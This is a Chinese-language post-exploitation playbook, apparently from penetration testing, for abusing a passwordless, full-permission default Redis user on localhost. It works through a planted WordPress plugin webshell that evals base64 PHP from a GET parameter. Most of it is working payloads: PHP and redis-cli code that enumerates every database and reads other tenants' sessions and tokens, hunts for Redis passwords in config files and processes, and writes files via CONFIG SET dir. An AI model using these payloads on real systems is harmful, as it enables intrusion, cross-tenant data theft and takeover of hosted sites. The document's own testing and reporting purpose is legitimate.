# 本机 Redis 默认用户免密全权（127.0.0.1:6379）

## 一、前置条件

1. **目标主机上有任意代码执行**（本例：WordPress 插件落地的 GET eval 马
   `/wp-content/plugins/all-in-one-wp-migration/<xx>.php/x?e=<base64(PHP)>`）。
   只用 HTTP 打不进来 —— Redis 只监听 `127.0.0.1`，公网 6379 不可达。
2. PHP 装了 redis 扩展（`extension_loaded('redis')`）或主机上有 `redis-cli` / 任意能发 TCP 的语言。
3. redis-server 以 `protected-mode yes` 运行也没关系：从 127.0.0.1 发起不受限。

## 二、载荷与请求

统一入口：`GET /wp-content/plugins/all-in-one-wp-migration/<shell>.php/x?e=<base64(PHP)>`
（把 PHP 代码 base64 后 URL 编码塞进 `e`，服务端 base64_decode + eval）。

### 0) 判有扩展 + 探活

```php
echo extension_loaded('redis')?'Y':'N';
$r=new Redis();$ok=$r->connect('127.0.0.1',6379,2.0);
echo $ok?'|connect-ok':'|connect-fail';
echo '|'.$r->rawCommand('ping');
```

### 1) 主判据一：无 AUTH 即成为 default 用户

```php
$r=new Redis();$r->connect('127.0.0.1',6379,2.0);
echo $r->rawCommand('acl','whoami').'|'.$r->ping();
```

期望回显：`default|1`

### 2) 主判据二：default 用户免密且全权

```php
$r=new Redis();$r->connect('127.0.0.1',6379,2.0);
echo implode("\n",$r->rawCommand('acl','list'));
```

期望含这一行（字段齐全即成立）：

```
user default on nopass sanitize-payload ~* &* +@all
```

* `nopass` = 无需口令
* `~*` = 全部 16 个 DB 的所有键
* `&*` = 全部 pub/sub channel
* `+@all` = 全部命令

### 3) 主判据三：跨应用 SELECT 读取（多租户边界失效）

```php
$r=new Redis();$r->connect('127.0.0.1',6379,2.0);
$out=[];
for($db=0;$db<16;$db++){
  if(!$r->select($db)) continue;
  $n=$r->dbsize();
  if($n>0){
    $k=$r->keys('*');
    $out[]="DB$db dbsize=$n sample=".implode(',',array_slice($k,0,3));
  }
}
echo implode("\n",$out);
```

单库版（本例 SELECT 1471 得到 197 个键）：

```php
$r=new Redis();$r->connect('127.0.0.1',6379,2.0);
$r->select(1471);
echo count($r->keys('*'));
```

判据：`SELECT <n>` 返回 true 且 `KEYS/DBSIZE` 拿到非本应用的键名前缀
（不同应用/租户的键前缀明显不同，例如 `qpyvgfzmnk:*`）。

### 4) 补证：服务端配置与版本

```php
$r=new Redis();$r->connect('127.0.0.1',6379,2.0);
echo implode("\n",$r->rawCommand('config','get','dir'));
echo "\n".implode("\n",$r->rawCommand('config','get','dbfilename'));
echo "\n".implode("\n",$r->rawCommand('info','server'));
```

期望：`dir=/var/lib/redis`、`dbfilename=dump.rdb`、`redis_version:8.10.3` 一类。

### 5) 有 shell 时的等价做法

```bash
redis-cli -h 127.0.0.1 -p 6379 ping
redis-cli -h 127.0.0.1 -p 6379 acl whoami      # default
redis-cli -h 127.0.0.1 -p 6379 acl list
redis-cli -h 127.0.0.1 -p 6379 -n 1471 dbsize
redis-cli -h 127.0.0.1 -p 6379 -n 1471 --scan | head
```

无 redis-cli / 无扩展时手写 RESP：`printf '*2\r\n$4\r\nPING\r\n$0\r\n\r\n' | nc 127.0.0.1 6379`

## 三、判据汇总（三条同时成立才算数）

| # | 观察 | 说明 |
|---|------|------|
| 1 | `acl whoami` → `default`，`ping` → `1` | 未做任何 AUTH 就已是默认用户 |
| 2 | `acl list` 含 `on nopass ... ~* &* +@all` | 免密 + 全键 + 全命令 |
| 3 | `SELECT <他库>` 成功且 `KEYS *` 返回他应用的键 | 越过多租户边界（不是"只读自己"） |

## 四、失败时的常见原因

| 现象 | 原因 / 处理 |
|------|-------------|
| `Class 'Redis' not found` | PHP 无 redis 扩展 → 用 `redis-cli`，或 PHP 里 `fsockopen` 手写 RESP |
| `-NOAUTH Authentication required` | 配了 `requirepass`（或 ACL default 非 nopass）→ 去 wp-config / .env / 容器 env / `ps aux \| grep redis-server` 找口令，再 `$r->auth('<PW>')` |
| `Connection refused` | Redis 走 unixsocket（`unixsocket /var/run/redis/redis.sock`）或非 6379 → `$r->connect('/var/run/redis/redis.sock')`，或读 `ss -lntp`/`ps` 确认端口 |
| `connect` 返回 false | 是别的容器/命名空间里的 Redis；本机没有 → 改从容器网络或 K8s 内网找 |
| `Protected mode` 报错 | 只发生在非 loopback 源地址；从 127.0.0.1 连接不会触发 |
| `SELECT` 返回 false / 报错 | `databases` 被调小（`CONFIG GET databases`） |

## 五、危害与后续价值（只读优先，写面慎用）

* **同机横向**：Cloudways 这类托管面板常把同一 Redis 给多应用共用不同 DB 号。命中后可直接读其他应用缓存的
  session / token / 验证码 / 限流键，往往是接管后台的最短路径。
* **配置面**：`CONFIG GET *` 读 maxmemory / 持久化路径 / 复制信息；`ACL LIST` 看是否还有别的账号。
* **写面（需授权且评估风险）**：`CONFIG SET dir` + `CONFIG SET dbfilename` + `SET` + `SAVE` 可写文件
  （受 redis 进程运行用户权限限制）；`FLUSHDB` / `REPLICAOF` 会直接破坏生产缓存，非授权场景**一律不做**。
* **报告口径**：这是"本地权限边界失效"（同主机任意低权进程都能读全部租户缓存），severity 按 medium 记，
  不要夸大成"公网 Redis 未授权"—— 外部扫描 6379 打不通正是它的真实边界。
